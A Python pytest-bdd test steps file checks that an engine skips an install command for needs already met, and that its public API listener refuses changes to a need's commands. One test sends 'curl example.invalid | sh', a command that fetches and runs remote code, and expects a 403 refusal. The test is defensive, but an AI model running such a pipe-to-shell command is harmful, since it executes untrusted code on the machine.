"""Steps of the `@task-1432` scenarios of `product/**/machine-needs.feature`: the needs of the machine."""
from pytest_bdd import given, then, when

from tests.engine.test_daemon import Machine
from tests.engine.test_settings_api import FakeDaemon, engine_text, put
from vataga.engine import api, describe, machine_check

UNMET = machine_check.unmet        # taken at import: the autouse `machine_ready` fixture stubs it for each test
WORKER = ["test-driven-development", "systematic-debugging", "verification-before-completion", "receiving-code-review"]


@given("the skills of the worker are installed")
def _installed(scene, monkeypatch):
    monkeypatch.delenv("VATAGA_CONFIG", raising=False)
    monkeypatch.setattr(machine_check, "unmet", UNMET)
    scene.listed = []

    def listing(loaded, adapter, client, now):
        scene.listed.append(adapter)
        return {"protocol": 1, "capabilities": {}, "skills": WORKER}
    monkeypatch.setattr(describe, "of", listing)
    scene.tmp.mkdir(exist_ok=True)
    scene.installed = scene.tmp / "installed"
    machine = scene.machine = Machine(scene.tmp)
    text = machine.engine_file.read_text().replace('adapter = "none"', 'adapter = "superpowers"')
    machine.engine_file.write_text(text + f'[machine.needs.skills]\nfix = "touch {scene.installed}"\n')


@when("the engine starts")
def _starts(scene):
    scene.daemon = scene.machine.daemon()
    scene.daemon.tick()


@then("no command that installs was run")
def _none_run(scene):
    assert scene.listed, "the need was not checked"
    assert scene.daemon.unmet_needs == []
    assert not scene.installed.exists()


@when('the public listener is sent another command for the need "skills"')
def _public(scene, monkeypatch):
    monkeypatch.delenv("VATAGA_CONFIG", raising=False)
    folder = scene.folder = scene.tmp
    folder.mkdir(exist_ok=True)
    (folder / "engine.toml").write_text(f'[api]\ntoken_file = "{folder / "api.token"}"\n\n[machine.needs.skills]\nfix = "true"\n')
    daemon = FakeDaemon(folder / "machine.toml")
    server = api.Server(daemon, daemon.loaded, ports=(0, 0))
    server.start()
    try:
        scene.before = engine_text(folder)
        scene.answers = [put(server, folder, {f"machine.needs.skills.{key}": "curl example.invalid | sh"}, listener="public")
                         for key in ("fix", "check")]
    finally:
        server.stop()


@then("it is refused, and the settings are as before")
def _refused(scene):
    assert [status for status, _ in scene.answers] == [403, 403], scene.answers
    assert engine_text(scene.folder) == scene.before
